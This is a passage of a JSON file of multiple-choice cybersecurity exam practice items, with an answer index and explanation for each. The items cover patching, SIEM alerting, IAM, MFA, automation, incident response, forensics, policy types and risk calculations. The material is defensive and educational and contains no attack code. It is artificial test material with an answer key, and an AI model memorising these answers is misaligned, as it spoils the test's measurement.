   "a": 1,
   "e": "A responsible disclosure policy gives outside researchers a safe, agreed way to report vulnerabilities and gives the vendor time to fix them before the details become public. A bounty program also accepts outside reports, but its defining feature is a reward for valid findings, which this manufacturer does not offer.",
   "d": 4
  },
  {
   "id": 166,
   "t": "vulnerability-remediation",
   "x": "A scan finds a critical vulnerability in the remote management service of a file server. The vendor says a patch will be ready in six weeks, and administrators rarely use the service. What should the team do in the meantime?",
   "o": [
    "Keep the service running and wait for the patch",
    "Mark the finding as low severity until a fix exists",
    "Turn off that service until the patch is released",
    "Change the server's IP address to hide it from scanners"
   ],
   "a": 2,
   "e": "When a patch is not yet available, a compensating control such as disabling the vulnerable service removes the exposure until the fix can be applied, and here the service is rarely needed anyway. Waiting for the patch leaves a critical, reachable flaw in place for six weeks with nothing reducing the risk.",
   "d": 4
  },
  {
   "id": 167,
   "t": "vulnerability-remediation",
   "x": "An administrator deploys a patch to 40 web servers, and the patch management console reports success on all of them. A follow-up vulnerability scan still detects the flaw on six servers. What should the team conclude about those six?",
   "o": [
    "They are not remediated until a scan confirms the fix",
    "They are remediated, because the console reported success",
    "They should be removed from future vulnerability scans",
    "They need no action, because 34 of 40 is an acceptable rate"
   ],
   "a": 0,
   "e": "Verification confirms that remediation worked, and a follow-up scan that still finds the flaw shows the fix did not take effect on those servers, perhaps because a service was not restarted. A success message from the patch console shows only that the installation ran; it does not prove the vulnerability is gone.",
   "d": 4
  },
  {
   "id": 168,
   "t": "vulnerability-remediation",
   "x": "The security team prepares a monthly vulnerability report for senior leadership, who want to know whether the remediation program is keeping up. Which content best serves this audience?",
   "o": [
    "The full raw output of every scan run during the month",
    "Open findings by severity and how long each has been open",
    "Proof-of-concept exploit code for each open vulnerability",
    "The configuration files of every server that was scanned"
   ],
   "a": 1,
   "e": "Internal reporting for leadership summarizes the state of the program, and open findings grouped by severity and age show whether fixes keep pace with new discoveries. The full raw output of every scan is too detailed for leaders to act on; it suits the analysts and administrators who carry out the remediation.",
   "d": 4
  },
  {
   "id": 169,
   "t": "security-monitoring",
   "x": "After a breach, investigators find that the attacker deleted the security logs on each compromised server before leaving. The company wants future evidence to survive this kind of cleanup. What should it implement?",
   "o": [
    "Run a weekly vulnerability scan on every server",
    "Increase the size of each server's local log files",
    "Enable full disk encryption on each server",
    "Forward logs as they are written to a central SIEM"
   ],
   "a": 3,
   "e": "Log aggregation sends events to a central SIEM as they happen, so an attacker who wipes a server's local logs cannot remove the copies already collected. Larger local log files keep more history on the server, but the attacker can still delete them along with everything else stored there.",
   "d": 4
  },
  {
   "id": 170,
   "t": "security-monitoring",
   "x": "A SIEM rule alerts when an account has more than 100 failed logins in one minute. A review shows that an attacker tried about 20 passwords a minute against several accounts for hours, and no alert fired. Which change would let the SIEM detect similar attacks in the future?",
   "o": [
    "Archive the authentication logs for a longer period",
    "Add the attacker's IP address to the firewall block list",
    "Tune the threshold and time window to catch slower attempts",
    "Send all existing alerts to the help desk instead of the SOC"
   ],
   "a": 2,
   "e": "Alert tuning adjusts thresholds and conditions so rules match real attack patterns, and lowering the count or lengthening the time window would catch this slower attack. Blocking the attacker's IP address stops this one source, but the rule would stay silent when the next attacker uses the same slow pace.",
   "d": 4
  },
  {
   "id": 171,
   "t": "security-monitoring",
   "x": "The SIEM alerts that a workstation in the accounting department is contacting a known command-and-control server every few minutes. An analyst confirms the traffic is real. What is the most appropriate immediate response?",
   "o": [
    "Run a full antivirus scan while the computer stays online",
    "Open a ticket to reimage the computer next week",
    "Reset the passwords of everyone in accounting",
    "Quarantine the computer from the network"
   ],
   "a": 3,
   "e": "Quarantining the workstation cuts off its connection to the attacker and stops the infection from spreading while the team investigates. Resetting passwords, scanning the machine while it stays online, or waiting for a scheduled reimage all leave the infected computer in contact with the command-and-control server.",
   "d": 4
  },
  {
   "id": 172,
   "t": "security-monitoring",
   "x": "Ransomware encrypted a file server at 2 a.m., and the security team learned of it at 9 a.m. from the SIEM's daily summary report. The SIEM had logged the suspicious activity as it happened. What change would most shorten the response time?",
   "o": [
    "Extend how long the SIEM archives raw log data",
    "Generate the summary report twice a day instead of once",
    "Add a dashboard to the security team's office display",
    "Configure real-time alerts that notify the on-call analyst"
   ],
   "a": 3,
   "e": "Alerting notifies people as soon as a rule matches, by text message, email, or an alarm in the SOC, so the on-call analyst could have acted within minutes. A dashboard shows the current state only to someone looking at it, and nobody was watching the office display at 2 a.m.",
   "d": 4
  },
  {
   "id": 173,
   "t": "security-tools",
   "x": "A company uses scanning and patching tools from three vendors, and each describes the same vulnerabilities and configuration checks in its own format, so results cannot be compared or acted on automatically. Which standard gives these tools a common language?",
   "o": [
    "SNMP",
    "NetFlow",
    "Syslog",
    "SCAP"
   ],
   "a": 3,
   "e": "SCAP is a NIST-maintained set of standards that lets security tools describe vulnerabilities and configuration checks the same way, so findings can be shared and remediated automatically across products. SNMP is a standard protocol as well, but it collects status information from network devices and does not describe vulnerabilities or configuration checks.",
   "d": 4
  },
  {
   "id": 174,
   "t": "security-tools",
   "x": "A lab runs instrument controllers that are supported by their vendor only if no third-party software is installed on them. The security team still needs to check their configurations and patch levels. Which approach fits?",
   "o": [
    "A persistent agent installed on each controller",
    "Agentless checks that leave nothing on the controllers",
    "Endpoint DLP with a local inspection agent",
    "Antivirus with daily signature updates"
   ],
   "a": 1,
   "e": "Agentless monitoring checks a system without leaving permanent software on it, which keeps the controllers within the vendor's support terms while still gathering configuration and patch data. A persistent agent would collect the same data continuously, but installing it is exactly what the vendor prohibits.",
   "d": 4
  },
  {
   "id": 175,
   "t": "security-tools",
   "x": "A network management system polls each switch every five minutes, so a failed power supply can go unnoticed for several minutes. The team wants immediate notice without increasing polling traffic. What should it configure?",
   "o": [
    "SNMP traps sent from the switches to the manager",
    "A shorter SNMP polling interval of ten seconds",
    "NetFlow export from each switch to a collector",
    "Port mirroring of switch traffic to a sensor"
   ],
   "a": 0,
   "e": "An SNMP trap is a message the device sends on its own, over UDP port 162, as soon as a threshold or fault occurs, so the manager learns of the failure right away. A shorter polling interval would detect the problem sooner, but only by adding the extra polling traffic the team wants to avoid.",
   "d": 4
  },
  {
   "id": 176,
   "t": "security-tools",
   "x": "A network team wants daily figures showing which hosts and applications use the most bandwidth on the company's internet link, so it can spot sudden changes from the usual pattern. The data must come from the edge routers without capturing packet contents. Which protocol fits?",
   "o": [
    "SNMP",
    "Syslog",
    "SCAP",
    "NetFlow"
   ],
   "a": 3,
   "e": "NetFlow summarizes each traffic flow, including its source, destination, ports, and byte counts, which shows who and what is using the link without storing packet contents. SNMP can report how busy each router interface is, but not which hosts or applications produced the traffic.",
   "d": 4
  },
  {
   "id": 177,
   "t": "log-data",
   "x": "A NetFlow record shows that a workstation sent a 2 MB HTTP request to an unfamiliar server, and a network sensor saved a full capture of that session. The analyst needs to see exactly what data the request contained. Which tool should the analyst use?",
   "o": [
    "A vulnerability scanner",
    "A packet analyzer",
    "A NetFlow collector",
    "An SNMP manager"
   ],
   "a": 1,
   "e": "A packet analyzer such as Wireshark decodes a captured session layer by layer, so the analyst can read the HTTP request and the data it carried. A NetFlow collector stores only flow summaries, such as addresses, ports, and byte counts, so it shows that the transfer happened but not what was sent.",
   "d": 4
  },
  {
   "id": 178,
   "t": "identity-and-access-management-d4",
   "x": "A contractor's engagement with a company ended on Friday. On the following Tuesday, file server logs show the contractor's account downloading project files from a home IP address. Which identity and access management process failed?",
   "o": [
    "Deprovisioning",
    "Provisioning",
    "Identity proofing",
    "Federation"
   ],
   "a": 0,
   "e": "Deprovisioning disables or removes an account and its access when the person no longer needs it, which should have happened when the engagement ended. Provisioning is the opposite step, creating the account and granting access when someone starts work, so it does not take access away at the end.",
   "d": 4
  },
  {
   "id": 179,
   "t": "identity-and-access-management-d4",
   "x": "A company hires developers in other countries whom it never meets in person. Before the onboarding system creates each new hire's account, an HR specialist holds a video call in which the new hire shows a government-issued photo ID that must match the HR record. Which IAM practice is the specialist performing?",
   "o": [
    "Permission assignment",
    "Identity proofing",
    "Account provisioning",
    "Federation"
   ],
   "a": 1,
   "e": "Identity proofing confirms that people are who they claim to be, for example by checking a government ID against known records, before an account is issued to them. Account provisioning creates the account and grants access, and it follows the proofing step rather than replacing it.",
   "d": 4
  },
  {
   "id": 180,
   "t": "identity-and-access-management-d4",
   "x": "Hospital staff sign in once to the hospital's identity provider and then open a cloud-based scheduling service without signing in again. Behind the scenes, the identity provider sends the service a digitally signed XML assertion that names the user. Which standard is in use?",
   "o": [
    "OAuth",
    "SAML",
    "LDAP",
    "Kerberos"
   ],
   "a": 1,
   "e": "SAML lets an identity provider vouch for a user to a separate service provider with signed XML assertions, a common way to deliver single sign-on to cloud applications. OAuth is built for authorization, letting an application reach resources on a user's behalf with access tokens, and it does not identify the user with XML assertions.",
   "d": 4
  },
  {
   "id": 181,
   "t": "identity-and-access-management-d4",
   "x": "A project management tool asks permission to read employees' calendars in the company's cloud email service. When an employee clicks Allow, the email service gives the tool a token limited to reading calendars, and the tool never sees the employee's password. Which framework provides this?",
   "o": [
    "Kerberos",
    "OAuth",
    "SAML",
    "LDAP"
   ],
   "a": 1,
   "e": "OAuth is an authorization framework: the user approves a limited scope, and the service issues an access token so a third-party application can act on the user's behalf without the user's password. SAML exchanges signed assertions to authenticate a user for single sign-on, and it does not grant an application scoped access to the user's data.",
   "d": 4
  },
  {
   "id": 182,
   "t": "access-controls-d4",
   "x": "At a defense agency, every file carries a classification label such as Secret or Top Secret, and every employee has a clearance level set by the security office. An employee who owns a Secret file cannot let a coworker without Secret clearance open it. Which access control model is in use?",
   "o": [
    "Discretionary access control",
    "Role-based access control",
    "Rule-based access control",
    "Mandatory access control"
   ],
   "a": 3,
   "e": "Mandatory access control compares the label on each resource with the clearance of each user, and only the administrator or security office can change them, so owners cannot share files at their own discretion. Discretionary access control is the model in which the owner decides who gets access, which is exactly what this agency prevents.",
   "d": 4
  },
  {
   "id": 183,
   "t": "access-controls-d4",
   "x": "An administrator configures the company's expense application so that its submission form accepts entries only from the company's managed browser. The setting applies to every user, whatever their role or department. Which access control model does this setting use?",
   "o": [
    "Discretionary access control",
    "Mandatory access control",
    "Rule-based access control",
    "Role-based access control"
   ],
   "a": 2,
   "e": "Rule-based access control applies conditions that an administrator sets on a resource, such as which browser may use a form, to everyone who tries to reach it. Role-based access control grants permissions according to job function, and this setting ignores the user's role entirely.",
   "d": 4
  },
  {
   "id": 184,
   "t": "access-controls-d4",
   "x": "A school district lets teachers open the online grade book only between 6 a.m. and 8 p.m. on school days. A teacher who tries to sign in at 11 p.m. is denied, although the same credentials work the next morning. Which access control model is the district using?",
   "o": [
    "Discretionary access control",
    "Mandatory access control",
    "Role-based access control",
    "Time-based access control"
   ],
   "a": 3,
   "e": "Time-based access control allows or denies access according to the time of day, and organizations in several regions must account for each user's time zone. Role-based access control explains why teachers can open the grade book at all, but not why a teacher with valid credentials is refused at night.",
   "d": 4
  },
  {
   "id": 185,
   "t": "multifactor-authentication",
   "x": "Engineers who work in a secure lab may not bring phones inside, and the lab has no cellular coverage. The company wants them to enter a one-time password as a second factor when they sign in to lab workstations. Which MFA method fits these limits?",
   "o": [
    "One-time passwords sent by text message",
    "A fingerprint reader on each workstation",
    "A hard token issued to each engineer",
    "A soft token app on each engineer's phone"
   ],
   "a": 2,
   "e": "A hard token is a small device that generates one-time passwords on its own, so it works without a phone or a network connection. A soft token generates the same kind of code, but it runs as an app on a phone, which engineers cannot bring into the lab.",
   "d": 4
  },
  {
   "id": 186,
   "t": "multifactor-authentication",
   "x": "Audit logs show that warehouse supervisors lend their hardware tokens to coworkers who forget their own, so sign-ins cannot be tied to the person who made them. Management wants a second factor that cannot be handed to someone else. Which factor should the company adopt?",
   "o": [
    "Biometrics, such as a fingerprint scan",
    "A longer PIN entered with the token",
    "One-time passwords sent by text message",
    "A soft token app on a company phone"
   ],
   "a": 0,
   "e": "Biometrics measure a physical characteristic of the user, so the factor cannot be lent the way a token, a phone, or a code can. A soft token app on a company phone has the same weakness as the hardware tokens, because a supervisor can hand over the phone or read the code to a coworker.",
   "d": 4
  },
  {
   "id": 187,
   "t": "password-security",
   "x": "Attackers stole a password list from an online shopping site and then signed in to an employee's corporate webmail with the same email address and password. The employee uses that one password everywhere because many passwords are hard to remember. Which practice would have prevented this sign-in?",
   "o": [
    "Complexity rules requiring symbols and numbers",
    "Mandatory password expiration every 90 days",
    "A unique password for each site, kept in a password manager",
    "A minimum password length of 12 characters"
   ],
   "a": 2,
   "e": "Using a different password for every account means a password stolen from one site does not work anywhere else, and a password manager makes that practical by generating and storing long, random passwords. Expiration and complexity rules do not stop reuse, because the employee can set the same new password on both sites.",
   "d": 4
  },
  {
   "id": 188,
   "t": "password-security",
   "x": "Every IT administrator at a company holds domain administrator rights at all times, so a phished administrator password gives an attacker full control. The security team wants to remove standing privileges without blocking legitimate maintenance. Which approach meets this goal?",
   "o": [
    "Move all administrators to one shared account with a long, complex password",
    "Shorten the administrator password expiration from 90 days to 30 days",
    "Give each administrator a second account that keeps permanent domain rights",
    "Grant administrator rights on approved request and remove them when the task ends"
   ],
   "a": 3,
   "e": "Granting elevated rights only when an approved task needs them, and removing them automatically afterward, is the JIT permissions practice of privileged access management, so a stolen password has no administrator rights attached most of the time. A second account with permanent domain rights separates daily work from administration, but its password still unlocks full control whenever it is stolen.",
   "d": 4
  },
  {
   "id": 189,
   "t": "scripting-and-automation",
   "x": "When HR marks a new hire as active, a script creates the person's directory account, adds it to the department's groups, and sets up a mailbox and home folder before the first day. Which automation use case does this script represent?",
   "o": [
    "Ticket management",
    "Resource provisioning",
    "User provisioning",
    "Continuous deployment"
   ],
   "a": 2,
   "e": "User provisioning automates creating accounts and assigning group memberships and resources for a person, so every new hire gets the same correct access on time. Resource provisioning creates infrastructure such as servers, storage, and network controls, not access for an individual user.",
   "d": 4
  },
  {
   "id": 190,
   "t": "scripting-and-automation",
   "x": "A company's cloud application adds web servers automatically during busy periods. The same automation applies the standard firewall rules and installs the monitoring agent on each new server before it receives traffic. Which automation use case is this?",
   "o": [
    "Resource provisioning",
    "User provisioning",
    "Anomaly detection",
    "Ticket management"
   ],
   "a": 0,
   "e": "Resource provisioning uses automation to create and configure infrastructure, and building the security controls into that step lets the environment scale without leaving new servers unprotected. User provisioning sets up accounts and access for people, not servers and their firewall rules.",
   "d": 4
  },
  {
   "id": 191,
   "t": "scripting-and-automation",
   "x": "A cleanup script deletes old log files from file servers each night. Before it deletes anything, it confirms that the target path is inside the approved log folder, and it stops with an alert if a run would remove more than 500 files. Which automation consideration do these checks address?",
   "o": [
    "Complexity",
    "Deployment",
    "Financial",
    "Guardrails"
   ],
   "a": 3,
   "e": "Guardrails are automated checks that validate input and block harmful actions, such as a script deleting far more than it should because of a bad path. Complexity is the concern that automation touching many systems needs careful testing, and these checks limit damage rather than reduce complexity.",
   "d": 4
  },
  {
   "id": 192,
   "t": "scripting-and-automation",
   "x": "A SOC wants every high-severity SIEM alert to open a case in the service desk system automatically, assign it to the correct team, and page the on-call analyst if nobody responds within 15 minutes. Which automation use case does this describe?",
   "o": [
    "Continuous integration",
    "Resource provisioning",
    "User provisioning",
    "Ticket management"
   ],
   "a": 3,
   "e": "Ticket management automation creates, routes, and escalates service desk tickets without manual triage, so serious alerts reach the right team quickly. User provisioning automates account creation for people and does not handle alerts or escalation.",
   "d": 4
  },
  {
   "id": 193,
   "t": "scripting-and-automation",
   "x": "Developers merge code changes several times a day, and the security team wants flawed code caught before it reaches production without slowing every release with manual reviews. Where should the team add automated security tests?",
   "o": [
    "In the CI/CD pipeline, failing any build that does not pass",
    "In a monthly vulnerability scan of the production servers",
    "In the change advisory board's weekly review meeting",
    "In a quarterly penetration test of the production systems"
   ],
   "a": 0,
   "e": "Continuous integration and continuous deployment pipelines build and test every change automatically, so security tests there catch flaws on each merge and stop them before deployment. A quarterly penetration test finds problems long after flawed code is already running in production.",
   "d": 4
  },
  {
   "id": 194,
   "t": "scripting-and-automation",
   "x": "An analyst proposes one script that removes a departing employee's access in the directory, VPN, email, payroll, and six cloud applications, each through its own API. Her manager approves it only after extensive testing and a plan to update the script whenever any of those systems changes. Which automation consideration is the manager addressing?",
   "o": [
    "Complexity",
    "Financial",
    "Enforcing baselines",
    "Guardrails"
   ],
   "a": 0,
   "e": "Automation that interacts with many systems is complex, so it needs thorough testing and ongoing updates when any connected system changes, or it can fail in ways that are hard to see. Guardrails are checks built into a script to block harmful actions; they do not address how many systems the script depends on.",
   "d": 4
  },
  {
   "id": 195,
   "t": "incident-response",
   "x": "EDR alerts show a workstation beaconing to a known command-and-control server and attempting SMB connections to other hosts. Investigators want the system's running state kept for analysis. What should the responder do next?",
   "o": [
    "Reimage the workstation from a known-good operating system image",
    "Power off the workstation to stop the malware from running",
    "Keep monitoring the workstation to learn more about the attacker",
    "Isolate the workstation from the network and leave it powered on"
   ],
   "a": 3,
   "e": "Containment stops an active attack from spreading, and network isolation cuts the workstation off from other hosts and from the attacker while its memory and running processes stay available to investigators. Powering off the workstation also stops the malware, but it destroys the running state the investigators asked to keep.",
   "d": 4
  },
  {
   "id": 196,
   "t": "incident-response",
   "x": "A company's web server was compromised, and the response team has found how the attacker got in. It has removed the attacker's web shell and the administrator account the attacker created. What else must the team do before returning the server to production to keep the same attacker from getting back in?",
   "o": [
    "Reset the passwords of all customer accounts",
    "Patch the weakness the attacker used to get in",
    "Restore the server from its most recent backup",
    "Block the attacker's IP address at the firewall"
   ],
   "a": 1,
   "e": "Eradication includes fixing the vulnerability the attacker exploited; if it stays open, the attacker can repeat the same attack once the server is back online. Blocking the attacker's IP address helps briefly, but attackers can switch addresses easily, and the flaw would still be exposed to anyone.",
   "d": 4
  },
  {
   "id": 197,
   "t": "incident-response",
   "x": "Two weeks after a phishing incident was resolved, the response team meets to review the timeline, discuss which early warning signs its monitoring missed, and decide what to change in the incident response plan. Which part of the process is this?",
   "o": [
    "Lessons learned",
    "Tabletop exercise",
    "Identification",
    "Threat hunting"
   ],
   "a": 0,
   "e": "Lessons learned is the post-incident step where the team reviews what happened and how well the response worked, then updates its plans and monitoring. A tabletop exercise is a discussion of a hypothetical scenario held to test a plan, while this meeting reviews a real incident that has already ended.",
   "d": 4
  },
  {
   "id": 198,
   "t": "incident-planning",
   "x": "A company has written a new incident response plan. Its leaders want department heads to talk through their decisions for a data breach scenario in a single afternoon, without touching production systems or sending any test attacks. Which testing approach fits?",
   "o": [
    "Simulation",
    "Tabletop exercise",
    "Penetration test",
    "Failover test"
   ],
   "a": 1,
   "e": "A tabletop exercise is a discussion-based walkthrough in which participants describe how they would respond to a scenario, so it tests the plan cheaply without affecting systems. A simulation carries out the test, for example by sending phishing messages or attempting data exfiltration, which these leaders want to avoid.",
   "d": 4
  },
  {
   "id": 199,
   "t": "incident-planning",
   "x": "After an incident is contained, analysts trace the attacker's steps through VPN logs and files left on a server. They conclude that a phishing email harvested a user's VPN password and that the VPN did not require MFA, and they report both as contributing factors. Which activity are the analysts performing?",
   "o": [
    "E-discovery",
    "Threat hunting",
    "Root cause analysis",
    "Tabletop exercise"
   ],
   "a": 2,
   "e": "Root cause analysis works out how an incident happened, using logs and artifacts the attacker left behind, and it often finds more than one cause, including human factors such as phishing. Threat hunting searches proactively for threats that have not been detected yet, while this team is explaining an incident it already knows about.",
   "d": 4
  },
  {
   "id": 200,
   "t": "incident-planning",
   "x": "A government advisory describes a new technique attackers are using against regional hospitals. Although no security tool has raised an alert, a hospital's analysts search the past 90 days of DNS and endpoint logs for signs of that technique. What are the analysts doing?",
   "o": [
    "Penetration testing",
    "Root cause analysis",
    "Threat hunting",
    "Vulnerability scanning"
   ],
   "a": 2,
   "e": "Threat hunting is a proactive search for attackers who may already be inside, often guided by intelligence such as an external advisory, instead of waiting for alerts. Root cause analysis explains how a known incident happened, but here no incident has been identified yet.",
   "d": 4
  },
  {
   "id": 201,
   "t": "digital-forensics",
   "x": "An investigator seizes a laptop and seals it in a numbered evidence bag. Each time the laptop moves to the forensic lab, to storage, or to outside counsel, the person receiving it signs a log with the date, time, and purpose. Which forensic practice is this?",
   "o": [
    "E-discovery",
    "Chain of custody",
    "Legal hold",
    "Order of volatility"
   ],
   "a": 1,
   "e": "Chain of custody documents everyone who handled the evidence and when, which shows a court that it was controlled and not tampered with between collection and trial. A legal hold instructs an organization to keep specified data from being deleted, but it does not track who handled a seized item.",
   "d": 4
  },
  {
   "id": 202,
   "t": "log-data",
   "x": "Several employees reported a phishing email that linked to a site at one external IP address. An analyst needs to find out which internal hosts tried to connect to that address and whether each connection was allowed or blocked. Which source should the analyst check first?",
   "o": [
    "Email header metadata",
    "Perimeter firewall logs",
    "Vulnerability scan reports",
    "Mail server application logs"
   ],
   "a": 1,
   "e": "Firewall logs record the source and destination addresses, ports, and disposition of each flow, so they show which internal hosts reached for the phishing site and whether the firewall allowed or blocked them. Mail server application logs show who received the message, not who later connected to the site it linked to.",
   "d": 4
  },
  {
   "id": 203,
   "t": "log-data",
   "x": "The antivirus service on a file server stopped at 2:14 a.m., and administrators never disable it. An analyst wants to know which account stopped the service and whether that account had failed sign-ins earlier in the night. Which data source is most useful?",
   "o": [
    "The file server's operating system logs",
    "NetFlow records for the server's subnet",
    "The weekly vulnerability scan report",
    "A packet capture from the core switch"
   ],
   "a": 0,
   "e": "Operating system logs on the server record security events such as services being stopped, account sign-ins, and failed authentication attempts, so they tie the change to an account. NetFlow records show which hosts exchanged traffic and how much, but they contain nothing about accounts or services on the server.",
   "d": 4
  },
  {
   "id": 204,
   "t": "log-data",
   "x": "An employee finds a photo of a restricted lab's whiteboard, covered in network diagrams, in a folder that all staff can open. Security wants to learn which phone model took the picture, when, and at what GPS coordinates. Which source provides these details?",
   "o": [
    "Wireless network logs",
    "Badge reader access logs",
    "The image file's metadata",
    "The shared folder's access log"
   ],
   "a": 2,
   "e": "Image files carry metadata that can record the device that took the picture, the date and time, and the GPS location. The shared folder's access log can show which account saved the file there, but not which phone took the photo or where it was taken.",
   "d": 4
  },
  {
   "id": 205,
   "t": "log-data",
   "x": "An IDS alert shows that a server sent data to an external host over an unusual port for ten minutes. The company's monitoring tools retain traffic data at the internet edge, and the analyst needs to see exactly which commands and data were sent during that session. Which source provides this?",
   "o": [
    "The IDS log entry",
    "NetFlow records",
    "A full packet capture",
    "Firewall logs"
   ],
   "a": 2,
   "e": "A packet capture records the full contents of each packet, so the analyst can reconstruct the commands and data exchanged. NetFlow records summarize who talked to whom, when, and how much, but they do not keep the payload.",
   "d": 4
  },
  {
   "id": 206,
   "t": "vulnerability-scanning",
   "x": "An attacker compromised a file server that the IT team had forgotten was still running. During the investigation, the analyst wants to know whether the server had been flagged before the breach for running an unsupported operating system or other critical weaknesses. Which data source should the analyst review?",
   "o": [
    "Firewall logs from the breach",
    "Packet captures from the breach",
    "Earlier vulnerability scan reports",
    "The SOC dashboard's current view"
   ],
   "a": 2,
   "e": "Vulnerability scan reports list the weaknesses a scanner found on each system, such as an unsupported operating system or a critical flaw, so earlier reports show what was exposed before the attack. Packet captures show the traffic during the breach, not the condition of the server beforehand.",
   "d": 4
  },
  {
   "id": 207,
   "t": "security-monitoring",
   "x": "During a three-week investigation, the lead investigator wants a summary of each day's VPN sign-ins for three suspect accounts delivered to her inbox every morning, without anyone running queries by hand. What should the SIEM administrator set up?",
   "o": [
    "A dashboard showing live activity",
    "An alert for each failed sign-in",
    "A scheduled automated report",
    "A packet capture of VPN traffic"
   ],
   "a": 2,
   "e": "Automated reports run on a schedule against the SIEM's stored data and deliver results to the people who need them, which fits a daily summary sent by email. A dashboard gives an at-a-glance view of current activity to someone watching it, but it does not deliver a daily history to the investigator's inbox.",
   "d": 4
  },
  {
   "id": 208,
   "t": "security-standards",
   "x": "A company's information security policy states that confidential data must be protected wherever it is stored or sent. A second document requires AES-256 on laptops and backup media and TLS 1.2 or later for all web traffic. What type of governance artifact is the second document?",
   "o": [
    "A standard",
    "A plan",
    "A guideline",
    "A procedure"
   ],
   "a": 0,
   "e": "A standard sets specific, mandatory requirements, such as approved algorithms and protocol versions, that put a broader policy into effect. A guideline offers recommendations that staff may adapt, but this document requires the settings rather than suggesting them.",
   "d": 5
  },
  {
   "id": 209,
   "t": "security-procedures",
   "x": "When an employee leaves, the help desk follows a document that lists, in order, how to disable the person's accounts, recover the laptop and badge, and hand the mailbox over to the manager. What type of artifact is this document?",
   "o": [
    "A policy",
    "A guideline",
    "A standard",
    "A procedure"
   ],
   "a": 3,
   "e": "A procedure gives ordered, step-by-step instructions for completing a specific task, so every technician handles a departure the same way. A policy states what the organization requires and why, but it does not walk staff through each action in sequence.",
   "d": 5
  },
  {
   "id": 210,
   "t": "security-policies",
   "x": "A fire destroys a company's primary data center. The IT team turns to a document that describes how to bring systems up at the alternate site, restore databases from backups, and reload applications in priority order. Which document is the team using?",
   "o": [
    "Acceptable use policy",
    "Disaster recovery plan",
    "Business continuity plan",
    "Incident response policy"
   ],
   "a": 1,
   "e": "A disaster recovery plan covers recovering technology after a major disruption, including the alternate site, data restoration, and the order in which applications come back. A business continuity plan focuses on keeping essential business functions running during the outage, often through manual workarounds, rather than on rebuilding the systems.",
   "d": 5
  },
  {
   "id": 211,
   "t": "security-policies",
   "x": "An employee installs cryptocurrency mining software on a company laptop and leaves it running overnight on the corporate network. Which policy most directly forbids this activity?",
   "o": [
    "Access control policy",
    "Bring your own device policy",
    "Acceptable use policy",
    "Data disposal policy"
   ],
   "a": 2,
   "e": "An acceptable use policy defines what employees may and may not do with company computers, networks, and other technology, and it gives the company grounds for discipline when it is broken. A bring your own device policy governs personally owned devices used for work, and this laptop belongs to the company.",
   "d": 5
  },
  {
   "id": 212,
   "t": "penetration-testing-d5",
   "x": "A software company publishes a web page telling outside security researchers how to report flaws in its products, which testing activities are allowed, and that it will not take legal action over good-faith reports. It offers no payment for findings. What has the company published?",
   "o": [
    "A vulnerability disclosure policy",
    "A privacy policy",
    "An acceptable use policy",
    "A bug bounty program"
   ],
   "a": 0,
   "e": "A vulnerability disclosure policy tells outside researchers how to report flaws, what testing is in bounds, and how the company will respond, which encourages responsible disclosure. A bug bounty program also accepts reports from researchers, but it pays rewards for valid findings, and this company offers none.",
   "d": 5
  },
  {
   "id": 213,
   "t": "securing-wireless-and-mobile-d5",
   "x": "Sales staff want to read company email on their personal phones. Before allowing it, the company decides that each phone must be enrolled in its MDM platform, keep work data in a separate managed container, and allow that container to be wiped remotely. Which policy should document these conditions?",
   "o": [
    "Bring your own device policy",
    "Data disposal policy",
    "Acceptable use policy",
    "Access control policy"
   ],
   "a": 0,
   "e": "A bring your own device policy sets the conditions under which employee-owned devices may reach company data, such as MDM enrollment, separation of work data, and remote wipe. An acceptable use policy defines permitted use of company technology in general, and it does not set the enrollment requirements for employees' own phones.",
   "d": 5
  },
  {
   "id": 214,
   "t": "asset-management-d5",
   "x": "A company replaces 300 laptops. A policy requires that every drive removed from them be shredded by an approved vendor, which must return a certificate of destruction listing each drive's serial number. Which type of policy contains this requirement?",
   "o": [
    "Bring your own device policy",
    "Acceptable use policy",
    "Data classification and retention policy",
    "Data disposal policy"
   ],
   "a": 3,
   "e": "A data disposal policy defines how media and data are destroyed at the end of their life, including approved methods and proof such as a certificate of destruction. A data classification and retention policy decides how data is labeled and how long it must be kept, not how a drive is destroyed afterward.",
   "d": 5
  },
  {
   "id": 215,
   "t": "risk-analysis",
   "x": "A company estimates that each ransomware outbreak on its file servers would cost $120,000 in recovery work and lost sales. It expects one such outbreak every five years. What is the annualized loss expectancy?",
   "o": [
    "$120,000",
    "$24,000",
    "$12,000",
    "$600,000"
   ],
   "a": 1,
   "e": "The single loss expectancy is $120,000, and one outbreak every five years gives an annualized rate of occurrence of 0.2, so the ALE is $120,000 times 0.2, or $24,000. Multiplying by five instead produces $600,000, which treats the five-year interval as five outbreaks a year.",
   "d": 5
  },
  {
   "id": 216,
   "t": "risk-analysis",
   "x": "Without a new email filtering service, a company's annualized loss expectancy from phishing is $80,000. With the service, it falls to $20,000. The service costs $45,000 per year. Is the service financially justified?",
   "o": [
    "Yes, because any control that lowers the ALE is worth its cost",
    "No, because a control's cost should be compared with the SLE instead",
    "No, because its yearly cost is higher than the remaining $20,000 ALE",
    "Yes, because it cuts expected yearly losses by more than it costs"
   ],
   "a": 3,
   "e": "The service reduces the ALE by $60,000 a year and costs $45,000, so it prevents $15,000 more in expected losses than it costs each year. Comparing the cost with the remaining $20,000 ALE ignores the losses the service prevents; the test is whether the reduction exceeds the cost.",
   "d": 5
  },
  {
   "id": 217,
   "t": "risk-analysis",
   "x": "Each entry in a company's risk register names one manager who is accountable for deciding how that risk is treated and for reporting its status at every review. What is this manager's role?",
   "o": [
    "Risk analyst",
    "Risk owner",
    "Change advisory board member",
    "Data custodian"
   ],
   "a": 1,
   "e": "A risk owner is the person accountable for a specific risk, including choosing its treatment and keeping its status current in the risk register. A risk analyst rates likelihood and impact and may recommend treatments, but the decision and the accountability for it belong to the owner.",
   "d": 5
  },
  {
   "id": 218,
   "t": "risk-management-strategies",
   "x": "A company plans to open an office in a country whose laws would require it to hand over its encryption keys to the government on request. After reviewing the risk assessment, leadership cancels the expansion. Which risk treatment did leadership choose?",
   "o": [
    "Accepting the risk",
    "Mitigating the risk",
    "Avoiding the risk",
    "Transferring the risk"
   ],
   "a": 2,
   "e": "Avoiding a risk means not doing the activity that creates it, so canceling the expansion removes the key-disclosure risk entirely. Mitigating the risk would keep the office and add controls to reduce the exposure, but here the company stopped the activity instead.",
   "d": 5
  },
  {
   "id": 219,
   "t": "business-impact-analysis-d5",
   "x": "Before writing its continuity plans, a hospital asks each department which of its processes are most critical, how long each could be unavailable before patient care suffers, and what an outage would cost per day. Which activity is the hospital performing?",
   "o": [
    "Business impact analysis",
    "Gap analysis",
    "Tabletop exercise",
